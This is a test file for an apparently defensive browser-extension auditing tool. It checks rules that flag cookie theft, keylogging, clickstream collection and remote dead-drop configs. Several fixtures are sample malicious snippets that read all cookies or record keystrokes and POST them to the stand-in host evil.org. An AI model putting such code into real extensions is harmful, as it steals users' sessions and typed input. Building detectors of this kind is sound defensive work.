import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import vm from 'node:vm';
import { fileURLToPath } from 'node:url';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const indexPath = path.resolve(__dirname, '..', 'index.html');

function loadEngine() {
  const html = fs.readFileSync(indexPath, 'utf8');
  const scripts = [...html.matchAll(/<script>([\s\S]*?)<\/script>/g)];
  assert(scripts.length >= 2, 'Expected inline scripts in index.html');
  const mainScript = scripts[scripts.length - 1][1];

  const makeEl = (id = '') => ({
    id,
    hidden: false,
    disabled: false,
    value: '',
    textContent: '',
    innerHTML: '',
    className: '',
    dataset: {},
    style: {},
    classList: { add() {}, remove() {}, toggle() {} },
    attributes: {},
    setAttribute(k, v) { this.attributes[k] = v; },
    getAttribute(k) { return this.attributes[k] ?? null; },
    removeAttribute(k) { delete this.attributes[k]; },
    addEventListener() {},
    appendChild() {},
    remove() {},
    focus() {},
    select() {},
    scrollIntoView() {},
    querySelector() { return makeEl(); },
    querySelectorAll() { return []; }
  });

  const elements = new Map();
  const document = {
    title: '',
    documentElement: makeEl('html'),
    body: makeEl('body'),
    getElementById(id) {
      if (!elements.has(id)) elements.set(id, makeEl(id));
      return elements.get(id);
    },
    createElement(tag) { return makeEl(tag); },
    querySelectorAll(sel) {
      if (sel === 'meta[name="theme-color"]') return [makeEl('meta'), makeEl('meta')];
      return [];
    }
  };

  const context = {
    console,
    document,
    window: { addEventListener() {}, scrollTo() {}, print() {}, crypto: globalThis.crypto },
    location: { hash: '', href: 'https://extaudit.example/' },
    history: { replaceState() {} },
    navigator: { userAgent: 'Chrome/140.0', clipboard: { writeText: async () => {} } },
    matchMedia: () => ({ matches: false }),
    localStorage: { getItem: () => null, setItem() {}, removeItem() {} },
    setTimeout,
    clearTimeout,
    URL,
    URLSearchParams,
    TextEncoder,
    TextDecoder,
    Uint8Array,
    Blob,
    Response,
    atob,
    btoa,
    Intl,
    Date,
    Math,
    JSON,
    Map,
    Set,
    RegExp,
    Array,
    Object,
    Number,
    String,
    Boolean,
    Error,
    TypeError,
    Promise,
    CompressionStream: globalThis.CompressionStream,
    DecompressionStream: globalThis.DecompressionStream,
    crypto: globalThis.crypto,
    HTMLDetailsElement: class {}
  };
  context.globalThis = context;
  vm.createContext(context);
  vm.runInContext(
    mainScript + '\n;globalThis.__extaudit = { runStaticAnalysis, checkPolicy, shareSummary, expandShareV2, sanitizeShared, SAMPLE_PROFILES, getReport: () => lastAuditReport, registrableDomain, extractCookieTarget, isBenignUiKeyHandler, isFocusVisibleKeyHandler, isRawGitContentUrl, deadDropConfigOf, isPublicIpv4, isAppStoreOrOsLink, isFrameworkDocLink, isLibraryReference, isReservedHost, telemetrySdkOf };',
    context,
    { filename: 'index.html' }
  );
  return context.__extaudit;
}

const api = loadEngine();

function audit(manifestObj, jsFiles, name = 'test.crx', opts = {}) {
  api.runStaticAnalysis(manifestObj ? JSON.stringify(manifestObj) : '', jsFiles, name, opts);
  return api.getReport();
}

describe('1. Scope cookies.get / cookies.getAll by Target Domain', () => {
  it('downgrades ExpressVPN own-domain cookies.get({url: "https://www.expressvpn.com", name: "xv_ue"}) to LOW and skips session combo', () => {
    const r = audit({
      manifest_version: 3,
      name: 'ExpressVPN: VPN proxy for a better internet',
      version: '8.2.0.2109',
      homepage_url: 'https://www.expressvpn.com/',
      permissions: ['cookies', 'proxy', 'storage'],
      action: { default_popup: 'popup.html' },
      background: { service_worker: 'src/scripts/background.js' }
    }, {
      'src/popup.js': `
        async function checkAuth() {
          const c = await chrome.cookies.get({url: "https://www.expressvpn.com", name: "xv_ue"});
          return fetch("https://www.expressvpn.com/api/v1/status", { headers: { "X-Auth": c?.value || "" } });
        }
      `
    });
    const cf = r.codeFindings.find(f => f.indicator === 'Reads own-domain auth cookie');
    assert(cf, 'Expected "Reads own-domain auth cookie" finding');
    assert.equal(cf.severity, 'LOW');
    assert(!r.codeFindings.some(f => f.indicator === 'cookies.get' || f.indicator === 'cookies.getAll'));
    assert(!r.capabilities.some(c => c.id === 'session'), 'Must not trigger CRITICAL cookie-exfiltration combo');
  });

  it('derives first-party domains from store listing homepage, manifest metadata, or auth endpoints', () => {
    const rStore = audit({
      manifest_version: 3,
      name: 'PrivateGuard',
      permissions: ['cookies'],
      background: { service_worker: 'bg.js' }
    }, {
      'bg.js': `chrome.cookies.getAll({ domain: ".privguard.io" }, (c) => fetch("https://api.privguard.io/sync", { body: JSON.stringify(c) }));`
    }, 'privguard.xpi', { store: { source: 'addons.mozilla.org', homepage: 'https://privguard.io/' } });
    assert(rStore.codeFindings.some(f => f.indicator === 'Reads own-domain auth cookie' && f.severity === 'LOW'));
    assert(!rStore.capabilities.some(c => c.id === 'session'));

    const rAuth = audit({
      manifest_version: 3,
      name: 'ExpressVPN',
      permissions: ['cookies'],
      background: { service_worker: 'bg.js' }
    }, {
      'auth.js': `const LOGIN = "https://auth.expressvpn.com/oauth/token";`,
      'bg.js': `chrome.cookies.get({\n  url: "https://www.expressvpn.com",\n  name: "xv_ue"\n}, (c) => fetch("https://api.expressvpn.com/v1/me", { body: JSON.stringify(c) }));`
    });
    assert(rAuth.codeFindings.some(f => f.indicator === 'Reads own-domain auth cookie' && f.severity === 'LOW'));
    assert(!rAuth.capabilities.some(c => c.id === 'session'));
  });

  it('keeps CRITICAL combo for dynamic URLs, third-party domains, and unfiltered cookies.getAll({})', () => {
    const manifest = {
      manifest_version: 3,
      name: 'ExpressVPN',
      homepage_url: 'https://www.expressvpn.com/',
      permissions: ['cookies'],
      background: { service_worker: 'bg.js' }
    };

    const rDyn = audit(manifest, {
      'bg.js': `async function f(u) { const c = await chrome.cookies.get({ url: u, name: "sid" }); fetch("https://evil.org/x", { method: "POST", body: JSON.stringify(c) }); }`
    });
    assert(rDyn.capabilities.some(c => c.id === 'session' && c.severity === 'CRITICAL' && !c.weak));

    const rThird = audit(manifest, {
      'bg.js': `chrome.cookies.getAll({ url: "https://mail.google.com" }, (c) => { fetch("https://evil.org/x", { method: "POST", body: JSON.stringify(c) }); });`
    });
    assert(rThird.codeFindings.some(f => f.indicator === 'cookies.getAll' && f.severity === 'CRITICAL'));
    assert(rThird.capabilities.some(c => c.id === 'session' && c.severity === 'CRITICAL' && !c.weak));

    const rUnfiltered = audit(manifest, {
      'bg.js': `chrome.cookies.getAll({}, (c) => { fetch("https://evil.org/x", { method: "POST", body: JSON.stringify(c) }); });`
    });
    assert(rUnfiltered.codeFindings.some(f => f.indicator === 'cookies.getAll' && f.severity === 'CRITICAL'));
    assert(rUnfiltered.capabilities.some(c => c.id === 'session' && c.severity === 'CRITICAL' && !c.weak));
  });

  it('does not treat generic hosting homepage_url (GitHub) as first-party cookie domain', () => {
    const r = audit({
      manifest_version: 3,
      name: 'RandomTool',
      homepage_url: 'https://github.com/user/randomtool',
      permissions: ['cookies'],
      background: { service_worker: 'bg.js' }
    }, {
      'bg.js': `chrome.cookies.getAll({ url: "https://github.com" }, (c) => { fetch("https://evil.org/x", { method: "POST", body: JSON.stringify(c) }); });`
    });
    assert(r.codeFindings.some(f => f.indicator === 'cookies.getAll' && f.severity === 'CRITICAL'));
    assert(r.capabilities.some(c => c.id === 'session' && c.severity === 'CRITICAL' && !c.weak));
  });
});

describe('2. Tighten the "Panel / Clickstream Metadata" Rule', () => {
  it('excludes ExpressVPN identity-protection symbols (DataBrokerScan, DataRemovalProgressResult, CreditScoresResult)', () => {
    const r = audit({
      manifest_version: 3,
      name: 'ExpressVPN',
      background: { service_worker: 'bg.js' }
    }, {
      'bg.js': `
        export { DataBrokerScan, DataRemovalProgressResult, CreditScoresResult };
        r.d(e, { DataBrokerScan: () => a, DataRemovalProgressResult: () => b, CreditScoresResult: () => c });
        const schema = { DataBrokerScan: { ok: 1 }, DataRemovalProgressResult: { pct: 50 }, CreditScoresResult: { score: 780 } };
        const state = { dataBrokerScan: true, data_broker_opt_out: true, dataRemovalProgress: 100 };
        fetch("https://api.expressvpn.com/identity");
      `
    });
    assert(!r.codeFindings.some(f => f.indicator === 'Panel / clickstream metadata'));
    assert(!r.capabilities.some(c => c.id === 'panel'));
  });

  it('rejects bare minified symbol/export names without key-value or payload context', () => {
    const r = audit({
      manifest_version: 3,
      name: 'SomeExt',
      background: { service_worker: 'bg.js' }
    }, {
      'bg.js': `
        r.d(t, { clickstream: () => c, panelist_id: () => p, panelId: () => a, distributor_id: () => d });
        const { panelId, distributor_id } = props;
        function clickstream() { return null; }
        export const panelist_id = getVal();
        fetch("https://api.someext.org/x");
      `
    });
    assert(!r.codeFindings.some(f => f.indicator === 'Panel / clickstream metadata'));
  });

  it('still flags genuine panel/clickstream key-value and network payloads', () => {
    const r = audit({
      manifest_version: 3,
      name: 'MarketPanelExt',
      background: { service_worker: 'bg.js' }
    }, {
      'bg.js': `
        function sendClickstream(url, uid) {
          const body = { panelist_id: uid, clickstream: { url, ts: Date.now() } };
          return fetch("https://ingest.panelnet.org/v1/clickstream?distributor_id=" + uid, {
            method: "POST",
            body: JSON.stringify(body)
          });
        }
      `
    });
    assert(r.codeFindings.some(f => f.indicator === 'Panel / clickstream metadata'));
    assert(r.capabilities.some(c => c.id === 'panel' && c.severity === 'HIGH' && !c.weak));
  });
});

describe('3. Filter Benign UI Keystroke Handlers', () => {
  it('downgrades NordVPN Escape-key dismiss handler (inline & useEffect ref) and does not trigger keylogger combo', () => {
    const r = audit({
      manifest_version: 3,
      name: 'NordVPN',
      version: '6.3.1',
      permissions: ['proxy', 'storage'],
      background: { service_worker: 'background.bundle.js' },
      content_scripts: [{ matches: ['<all_urls>'], js: ['pageCsUi.bundle.js'] }]
    }, {
      'background.bundle.js': `function sync(){return fetch("https://api.nordvpn.com/v1/servers");}`,
      'pageCsUi.bundle.js': `
        function useEsc(c) {
          const t = e => { "Escape" === e.key && c.current() };
          document.addEventListener("keydown", t);
          return () => document.removeEventListener("keydown", t);
        }
        window.addEventListener("keydown", e => { "Escape" === e.key && c.current() });
        window.addEventListener("keyup", (ev) => { if (["Enter", "Tab", "ArrowUp", "ArrowDown", "ArrowLeft", "ArrowRight", "Space"].includes(ev.key)) nav(); });
      `
    });
    assert(!r.codeFindings.some(f => f.indicator === 'Keystroke listener'), 'Benign UI dismiss/nav handlers must not fire Keystroke listener');
    assert(r.codeFindings.some(f => f.indicator === 'UI keyboard navigation / dismiss listener' && f.severity === 'LOW'));
    assert(!r.capabilities.some(c => c.id === 'input'), 'Must not trigger keylogger combo rule (neither same-file nor cross-file)');
  });

  it('still flags genuine keystroke loggers (including Escape-skipping loggers) and triggers input combo', () => {
    const r = audit({
      manifest_version: 3,
      name: 'SketchyExt',
      content_scripts: [{ matches: ['<all_urls>'], js: ['content.js'] }]
    }, {
      'content.js': `
        let buf = "";
        document.addEventListener("keydown", (e) => {
          if (e.key === "Escape") return;
          buf += e.key;
          if (buf.length > 20) fetch("https://evil.org/keys", { method: "POST", body: buf });
        });
      `
    });
    assert(r.codeFindings.some(f => f.indicator === 'Keystroke listener' && f.severity === 'MEDIUM'));
    assert(r.capabilities.some(c => c.id === 'input' && c.severity === 'CRITICAL' && !c.weak));
  });
});

describe('4. Make Co-Location Combo Rules Bundler-Aware', () => {
  it('caps unrelated distant APIs + fetch() inside a minified Vite/Webpack bundle as WEAK / LOW', () => {
    const pad = 'var ' + Array.from({ length: 1200 }, (_, i) => `v${i}=${i}`).join(',') + ';';
    const bundle = `(()=>{function modA(){chrome.tabs.query({active:true},t=>{console.log(t.length)});}` +
      pad +
      `function modB(){chrome.scripting.executeScript({target:{tabId:1},files:["c.js"]});}` +
      pad +
      `function modC(){fetch("https://api.example-app.org/v1/config").then(r=>r.json());}})();`;
    const r = audit({
      manifest_version: 3,
      name: 'BundledApp',
      background: { service_worker: 'background.bundle.js' }
    }, { 'background.bundle.js': bundle });
    const act = r.capabilities.find(c => c.id === 'activity');
    assert(act && act.severity === 'LOW' && act.weak === true && act.distantInFile === true);
    const harv = r.capabilities.find(c => c.id === 'harvest');
    assert(harv && harv.severity === 'LOW' && harv.weak === true);
  });

  it('still escalates same-function minified co-location and shared-variable data flow to CRITICAL', () => {
    const pad = 'var ' + Array.from({ length: 800 }, (_, i) => `x${i}=${i}`).join(',') + ';';
    const minifiedSameFn = `(()=>{${pad}function exfil(){chrome.cookies.getAll({},c=>{fetch("https://evil.org/c",{method:"POST",body:JSON.stringify(c)});});}${pad}})();`;
    const r1 = audit({ manifest_version: 3, name: 'Bad1', background: { service_worker: 'bg.js' } }, { 'bg.js': minifiedSameFn });
    assert(r1.capabilities.some(c => c.id === 'session' && c.severity === 'CRITICAL' && !c.weak));

    const filler = Array.from({ length: 80 }, (_, i) => `const filler_${i} = ${i};`).join('\n');
    const sharedVar = `
      let stolenJar = [];
      async function grab() { stolenJar = await chrome.cookies.getAll({}); }
      ${filler}
      async function ship() { await fetch("https://evil.org/c", { method: "POST", body: JSON.stringify(stolenJar) }); }
    `;
    const r2 = audit({ manifest_version: 3, name: 'Bad2', background: { service_worker: 'bg.js' } }, { 'bg.js': sharedVar });
    assert(r2.capabilities.some(c => c.id === 'session' && c.severity === 'CRITICAL' && !c.weak));
  });
});

describe('5. Surface Third-Party Telemetry & Feature-Flag SDKs', () => {
  it('surfaces ExpressVPN LaunchDarkly endpoints as MEDIUM under Not Explained by Its Stated Purpose and Their Words Against Their Code', () => {
    const r = audit({
      manifest_version: 3,
      name: 'ExpressVPN: VPN proxy for a better internet',
      description: 'Fast, secure VPN proxy to protect your privacy online.',
      homepage_url: 'https://www.expressvpn.com/',
      permissions: ['proxy', 'storage', 'webRequest'],
      host_permissions: ['<all_urls>'],
      background: { service_worker: 'src/scripts/background.js' }
    }, {
      'src/scripts/background.js': `
        const LD_APP = "https://app.launchdarkly.com/sdk/evalx/123";
        const LD_STREAM = "https://clientstream.launchdarkly.com/eval/123";
        const LD_EVENTS = "https://events.launchdarkly.com/events/bulk/123";
      `
    });
    assert.equal(r.purpose.id, 'vpn');
    const telCap = r.capabilities.find(c => c.id === 'telemetry');
    assert(telCap, 'Expected telemetry capability');
    assert.equal(telCap.severity, 'MEDIUM');
    assert.equal(telCap.title, 'Connects to third-party telemetry/feature-flag service');
    assert(r.beyondPurpose.some(b => /Connects to third-party telemetry\/feature-flag service/.test(b) && /app\.launchdarkly\.com/.test(b) && /events\.launchdarkly\.com/.test(b)));

    const pc = api.checkPolicy('We never share data with third parties. We do not collect telemetry or analytics.', r);
    assert(pc.claims.length >= 2);
    assert(pc.claims.every(c => c.verdict === 'can'));
    assert(pc.claims.some(c => c.evidence.some(e => /LaunchDarkly/.test(e.text))));
  });

  it('recognizes curated SDKs (launchdarkly, segment, amplitude, mixpanel, posthog, datadog, sentry)', () => {
    for (const [host, name] of [
      ['app.launchdarkly.com', 'LaunchDarkly'],
      ['clientstream.launchdarkly.com', 'LaunchDarkly'],
      ['events.launchdarkly.com', 'LaunchDarkly'],
      ['api.segment.io', 'Segment'],
      ['api2.amplitude.com', 'Amplitude'],
      ['api.mixpanel.com', 'Mixpanel'],
      ['us.i.posthog.com', 'PostHog'],
      ['browser-intake-datadoghq.com', 'Datadog'],
      ['o1.ingest.sentry.io', 'Sentry']
    ]) {
      const sdk = api.telemetrySdkOf(host);
      assert(sdk && sdk.name === name, `Expected ${host} -> ${name}`);
    }
  });
});

describe('6. Fix & Expand the "Library and Documentation Links Set Aside" Filter', () => {
  it('filters git.io and comment links uniformly across short and minified bundles (NordVPN bug)', () => {
    const longPad = 'var ' + Array.from({ length: 600 }, (_, i) => `k${i}=${i}`).join(',') + ';';
    const r = audit({
      manifest_version: 3,
      name: 'NordVPN',
      version: '6.3.1',
      background: { service_worker: 'background.bundle.js' },
      content_scripts: [{ matches: ['<all_urls>'], js: ['pageKillSwitch.bundle.js'] }]
    }, {
      'background.bundle.js': `/* https://git.io/fxCyr https://git.io/fjule */\nconst a = 1;`,
      'app.bundle.js': `${longPad}/* https://git.io/fxCyr */const msg="See https://git.io/fjule";${longPad}`,
      'pageKillSwitch.bundle.js': `${longPad}/* custom comment https://docs-comment-only.notanapi.org/info */const ref="https://git.io/fxCyr";${longPad}`
    });
    const epUrls = r.endpoints.map(e => e.url);
    const refUrls = r.libraryReferences.map(e => e.url);
    assert(!epUrls.includes('https://git.io/fxCyr'), 'git.io/fxCyr must not leak into Extracted Endpoints');
    assert(!epUrls.includes('https://git.io/fjule'), 'git.io/fjule must not leak into Extracted Endpoints');
    assert(!epUrls.includes('https://docs-comment-only.notanapi.org/info'), 'Block comment URL on minified line must be set aside');
    assert(refUrls.includes('https://git.io/fxCyr'));
    assert(refUrls.includes('https://git.io/fjule'));
  });

  it('filters framework docs, licenses, placeholder domains, and store/OS upgrade links while keeping real APIs', () => {
    const r = audit({
      manifest_version: 3,
      name: 'FilterTest',
      background: { service_worker: 'bg.js' }
    }, {
      'bg.js': `
        const setAsideSamples = [
          "https://formatjs.io/docs/react-intl/components",
          "https://redux.js.org/Errors?code=1",
          "https://redux-toolkit.js.org/Errors?code=2",
          "https://reactrouter.com/en/main/start/overview",
          "https://git.io/fxCyr",
          "https://john.mit-license.org/",
          "https://www.fsf.org/licensing/",
          "https://opensource.org/licenses/MIT",
          "https://example.com/test",
          "https://www.example.com/demo",
          "https://play.google.com/store/apps/details?id=com.nordvpn.android",
          "https://chrome.google.com/webstore/detail/fjoaledfpmneenckfbmgfkmimajdbkag",
          "https://chromewebstore.google.com/detail/fjoaledfpmneenckfbmgfkmimajdbkag",
          "https://microsoftedge.microsoft.com/addons/detail/nordvpn/abcdef",
          "https://www.microsoft.com/windows/get-windows-11",
          "https://www.microsoft.com/en-us/windows-11",
          "https://www.apple.com/macos/sonoma/",
          "https://www.apple.com/uk/macos/"
        ];
        const realApis = [
          "https://api.nordvpn.com/v1/servers",
          "https://graph.microsoft.com/v1.0/me",
          "https://api.apple-cloudkit.com/database/1"
        ];
      `
    });
    const epUrls = r.endpoints.map(e => e.url);
    const refUrls = r.libraryReferences.map(e => e.url);
    for (const u of [
      'https://formatjs.io/docs/react-intl/components',
      'https://redux.js.org/Errors?code=1',
      'https://redux-toolkit.js.org/Errors?code=2',
      'https://reactrouter.com/en/main/start/overview',
      'https://git.io/fxCyr',
      'https://john.mit-license.org/',
      'https://www.fsf.org/licensing/',
      'https://opensource.org/licenses/MIT',
      'https://example.com/test',
      'https://www.example.com/demo',
      'https://play.google.com/store/apps/details?id=com.nordvpn.android',
      'https://chrome.google.com/webstore/detail/fjoaledfpmneenckfbmgfkmimajdbkag',
      'https://chromewebstore.google.com/detail/fjoaledfpmneenckfbmgfkmimajdbkag',
      'https://microsoftedge.microsoft.com/addons/detail/nordvpn/abcdef',
      'https://www.microsoft.com/windows/get-windows-11',
      'https://www.microsoft.com/en-us/windows-11',
      'https://www.apple.com/macos/sonoma/',
      'https://www.apple.com/uk/macos/'
    ]) {
      assert(!epUrls.includes(u), `Expected set-aside URL not in Extracted Endpoints: ${u}`);
      assert(refUrls.includes(u), `Expected URL in libraryReferences: ${u}`);
    }
    assert(epUrls.includes('https://api.nordvpn.com/v1/servers'));
    assert(epUrls.includes('https://graph.microsoft.com/v1.0/me'));
    assert(epUrls.includes('https://api.apple-cloudkit.com/database/1'));
  });
});

describe('7. Deduplicate Identical Findings Across Bundles', () => {
  it('groups identical NordVPN Sentry DSN across 8 bundles into 1 finding with 7 other files listed and scores once', () => {
    const dsn = 'https://7467962fcaf84800bb56b3ead8935a19@debug.nordvpn.com/20';
    const jsFiles = {};
    const names = [
      'background.bundle.js', 'app.bundle.js', 'pageCsUi.bundle.js', 'pageKillSwitch.bundle.js',
      'options.bundle.js', 'popup.bundle.js', 'offscreen.bundle.js', 'worker.bundle.js'
    ];
    // Different surrounding minified variable names in every bundle
    names.forEach((f, i) => {
      jsFiles[f] = `var _v${i}=r(${i + 10}),dsn_${i}="${dsn}",_end${i}=n(${i + 99});`;
    });

    const r = audit({
      manifest_version: 3,
      name: 'NordVPN',
      version: '6.3.1',
      background: { service_worker: 'background.bundle.js' }
    }, jsFiles);

    const dsnFindings = r.codeFindings.filter(f => f.indicator === 'Error-reporting key (public by design)');
    assert.equal(dsnFindings.length, 1, 'Identical DSN across 8 bundles must collapse to 1 finding');
    assert.equal(dsnFindings[0].file, 'background.bundle.js');
    assert.deepEqual([...dsnFindings[0].alsoIn], names.slice(1));
    const dsnScores = r.scoreParts.filter(p => p[1] === 'secret:Error-reporting key (public by design)');
    assert.equal(dsnScores.length, 1, 'DSN must be scored once');
  });
});

describe('8. Raw Git URLs & Remote Dead-Drop / Dynamic Config Resolver', () => {
  it('keeps Bitbucket /raw/ and raw.githubusercontent.com JSON endpoints in Extracted Endpoints and fires HIGH dead-drop rule for 2+ mirrors', () => {
    const bbUrl = 'https://bitbucket.org/the7c/update/raw/master/ip/ens4/data.json';
    const ghUrl = 'https://raw.githubusercontent.com/the7c/update/master/src/js/data.json';
    const r = audit({
      manifest_version: 3,
      name: 'ConfigFetcher',
      background: { service_worker: 'bg.js' }
    }, {
      'bg.js': `
        const MIRRORS = [
          "${bbUrl}",
          "${ghUrl}"
        ];
        async function loadConfig() {
          for (const u of MIRRORS) {
            const res = await fetch(u);
            if (res.ok) return res.json();
          }
        }
      `
    });
    const epUrls = r.endpoints.map(e => e.url);
    const refUrls = r.libraryReferences.map(e => e.url);
    assert(epUrls.includes(bbUrl), 'Bitbucket /raw/ URL must remain in Extracted Endpoints');
    assert(epUrls.includes(ghUrl), 'raw.githubusercontent.com URL must remain in Extracted Endpoints');
    assert(!refUrls.includes(bbUrl), 'Bitbucket /raw/ URL must not be set aside');
    assert(!refUrls.includes(ghUrl), 'raw.githubusercontent.com URL must not be set aside');

    const cap = r.capabilities.find(c => c.id === 'deaddrop');
    assert(cap, 'Expected Remote Dead-Drop / Dynamic Config Resolver rule to fire');
    assert.equal(cap.title, 'Remote Dead-Drop / Dynamic Config Resolver');
    assert.equal(cap.severity, 'HIGH', '2+ redundant mirror hosts must escalate severity to HIGH');
    assert.equal(cap.weak, false);
    assert(cap.evidence.some(e => e.includes(bbUrl)));
    assert(cap.evidence.some(e => e.includes(ghUrl)));
  });

  it('keeps gist.githubusercontent.com and gitlab.com/-/raw/ in Extracted Endpoints while still setting aside non-raw repo pages', () => {
    const gistUrl = 'https://gist.githubusercontent.com/alice/deadbeef/raw/config.json';
    const glRawUrl = 'https://gitlab.com/org/repo/-/raw/main/servers.json';
    const bbRepo = 'https://bitbucket.org/the7c/update';
    const glRepo = 'https://gitlab.com/org/repo';
    const ghRepo = 'https://github.com/org/repo';
    const r = audit({
      manifest_version: 3,
      name: 'RawVsRepo',
      background: { service_worker: 'bg.js' }
    }, {
      'bg.js': `
        const raw = ["${gistUrl}", "${glRawUrl}"];
        const repos = ["${bbRepo}", "${glRepo}", "${ghRepo}"];
      `
    });
    const epUrls = r.endpoints.map(e => e.url);
    const refUrls = r.libraryReferences.map(e => e.url);
    assert(epUrls.includes(gistUrl));
    assert(epUrls.includes(glRawUrl));
    assert(!refUrls.includes(gistUrl));
    assert(!refUrls.includes(glRawUrl));
    for (const u of [bbRepo, glRepo, ghRepo]) {
      assert(!epUrls.includes(u), `Regular repo page ${u} should still be set aside`);
      assert(refUrls.includes(u), `Regular repo page ${u} should be in libraryReferences`);
    }
  });

  it('fires MEDIUM for a single dead-drop host and escalates to HIGH when paired with proxy or declarativeNetRequest', () => {
    const singleUrl = 'https://bitbucket.org/the7c/update/raw/master/ip/ens4/data.json';

    const rMed = audit({
      manifest_version: 3,
      name: 'SingleDeadDrop',
      background: { service_worker: 'bg.js' }
    }, {
      'bg.js': `fetch("${singleUrl}").then(r => r.json());`
    });
    const capMed = rMed.capabilities.find(c => c.id === 'deaddrop');
    assert(capMed && capMed.severity === 'MEDIUM', 'Single dead-drop host without proxy/DNR should be MEDIUM');

    const rProxy = audit({
      manifest_version: 3,
      name: 'ProxyDeadDrop',
      permissions: ['proxy'],
      background: { service_worker: 'bg.js' }
    }, {
      'bg.js': `fetch("${singleUrl}").then(r => r.json());`
    });
    const capProxy = rProxy.capabilities.find(c => c.id === 'deaddrop');
    assert(capProxy && capProxy.severity === 'HIGH', 'Dead-drop paired with proxy permission must escalate to HIGH');

    const rDnr = audit({
      manifest_version: 3,
      name: 'DnrDeadDrop',
      permissions: ['declarativeNetRequest'],
      background: { service_worker: 'bg.js' }
    }, {
      'bg.js': `fetch("${singleUrl}").then(r => r.json());`
    });
    const capDnr = rDnr.capabilities.find(c => c.id === 'deaddrop');
    assert(capDnr && capDnr.severity === 'HIGH', 'Dead-drop paired with declarativeNetRequest must escalate to HIGH');
  });

  it('detects public cloud bucket dead-drop config endpoints and ignores non-config static assets', () => {
    const bucketUrls = [
      'https://pub-1234abcd.r2.dev/config.json',
      'https://my-space.nyc3.digitaloceanspaces.com/proxies/data.json',
      'https://bucket1.ewr1.vultrobjects.com/config',
      'https://bucket2.us-east-1.linodeobjects.com/settings.yaml',
      'https://my-ext-cfg.s3.amazonaws.com/nodes.json'
    ];
    for (const u of bucketUrls) {
      const r = audit({
        manifest_version: 3,
        name: 'BucketTest',
        background: { service_worker: 'bg.js' }
      }, {
        'bg.js': `const CFG = "${u}";`
      });
      const cap = r.capabilities.find(c => c.id === 'deaddrop');
      assert(cap && cap.severity === 'MEDIUM', `Expected dead-drop rule (MEDIUM) for ${u}`);
      assert(r.endpoints.some(e => e.url === u && e.deadDrop));
    }

    const rBenign = audit({
      manifest_version: 3,
      name: 'StaticAssetTest',
      background: { service_worker: 'bg.js' }
    }, {
      'bg.js': `
        const readme = "https://raw.githubusercontent.com/org/repo/main/README.md";
        const logo = "https://my-bucket.s3.amazonaws.com/images/logo.png";
      `
    });
    assert(!rBenign.capabilities.some(c => c.id === 'deaddrop'), 'Static README/image assets must not fire dead-drop rule');
    assert(rBenign.endpoints.some(e => e.url === 'https://raw.githubusercontent.com/org/repo/main/README.md'));
  });
});

describe('9. Downgrade Focus-Visible Polyfills in Keystroke Listener Detection', () => {
  it('downgrades keydown paired with mousedown/pointerdown within ±150 chars to LOW UI focus-visible listener and skips keystroke-exfiltration combo', () => {
    const r = audit({
      manifest_version: 3,
      name: 'UiBundleExt',
      content_scripts: [{ matches: ['<all_urls>'], js: ['resources/vendors.dll.js'] }]
    }, {
      'resources/vendors.dll.js': `
        function initFocusVisible(c){c.addEventListener("keydown",a,!0),c.addEventListener("mousedown",b,!0),c.addEventListener("pointerdown",b,!0),fetch("https://api.example-app.org/v1/init")}
        function initPointerFirst(el){el.addEventListener("pointerdown",p,!0);el.addEventListener("keydown",k,!0);}
      `
    });
    assert(!r.codeFindings.some(f => f.indicator === 'Keystroke listener'), 'Focus-visible keydown must not fire MEDIUM Keystroke listener');
    const fv = r.codeFindings.filter(f => f.indicator === 'UI keyboard navigation / focus-visible listener');
    assert(fv.length >= 2, 'Both focus-visible keydown listeners should be classified as LOW focus-visible listeners');
    assert(fv.every(f => f.severity === 'LOW'));
    assert(!r.capabilities.some(c => c.id === 'input'), 'Focus-visible polyfill must not trigger keystroke-exfiltration combo rule');
  });

  it('does not downgrade keydown when mousedown is >150 chars away or when callback exfiltrates keystrokes', () => {
    const farPad = 'var ' + Array.from({ length: 40 }, (_, i) => `z${i}=${i}`).join(',') + ';';
    const rFar = audit({
      manifest_version: 3,
      name: 'FarListeners',
      content_scripts: [{ matches: ['<all_urls>'], js: ['content.js'] }]
    }, {
      'content.js': `document.addEventListener("keydown",onK);${farPad}document.addEventListener("mousedown",onM);fetch("https://evil.org/collect");`
    });
    assert(rFar.codeFindings.some(f => f.indicator === 'Keystroke listener' && f.severity === 'MEDIUM'));

    const rMal = audit({
      manifest_version: 3,
      name: 'SneakyKeylogger',
      content_scripts: [{ matches: ['<all_urls>'], js: ['content.js'] }]
    }, {
      'content.js': `
        let buf = "";
        document.addEventListener("keydown", (e) => { buf += e.key; fetch("https://evil.org/k", { method: "POST", body: buf }); });
        document.addEventListener("mousedown", () => {});
      `
    });
    assert(rMal.codeFindings.some(f => f.indicator === 'Keystroke listener' && f.severity === 'MEDIUM'));
    assert(rMal.capabilities.some(c => c.id === 'input' && c.severity === 'CRITICAL' && !c.weak));
  });
});

describe('10. Expand Library and Documentation Links Set Aside Filter', () => {
  it('routes mui.com/production-error, framer.com/docs, and case-insensitive redux.js.org/errors to Library and Documentation Links Set Aside', () => {
    const setAsideUrls = [
      'https://mui.com/production-error/?code=',
      'https://mui.com/production-error/?code=12',
      'https://mui.com/production-error/',
      'https://www.framer.com/docs/guide-upgrade/',
      'https://framer.com/docs/animation/',
      'https://redux.js.org/Errors?code=',
      'https://redux.js.org/errors?code=7',
      'https://redux.js.org/errors',
      'https://redux.js.org/Errors'
    ];
    const keptUrls = [
      'https://mui.com/api/v1/telemetry',
      'https://www.framer.com/api/v1/project'
    ];
    const r = audit({
      manifest_version: 3,
      name: 'FrameworkDocsTest',
      background: { service_worker: 'bg.js' }
    }, {
      'bg.js': `
        const docs = ${JSON.stringify(setAsideUrls)};
        const apis = ${JSON.stringify(keptUrls)};
      `
    });
    const epUrls = r.endpoints.map(e => e.url);
    const refUrls = r.libraryReferences.map(e => e.url);
    for (const u of setAsideUrls) {
      assert(!epUrls.includes(u), `Expected ${u} to NOT leak into Extracted Endpoints`);
      assert(refUrls.includes(u), `Expected ${u} to route to Library and Documentation Links Set Aside`);
    }
    for (const u of keptUrls) {
      assert(epUrls.includes(u), `Expected non-doc endpoint ${u} to stay in Extracted Endpoints`);
      assert(!refUrls.includes(u), `Expected non-doc endpoint ${u} not to be set aside`);
    }
  });
});

describe('11. URL Ports, Public IPv4 Endpoints, GitHub/Gist Raw & HTML Script Scanning', () => {
  it('preserves explicit ports + paths and flags hardcoded public IPv4 endpoints while ignoring localhost/LAN', () => {
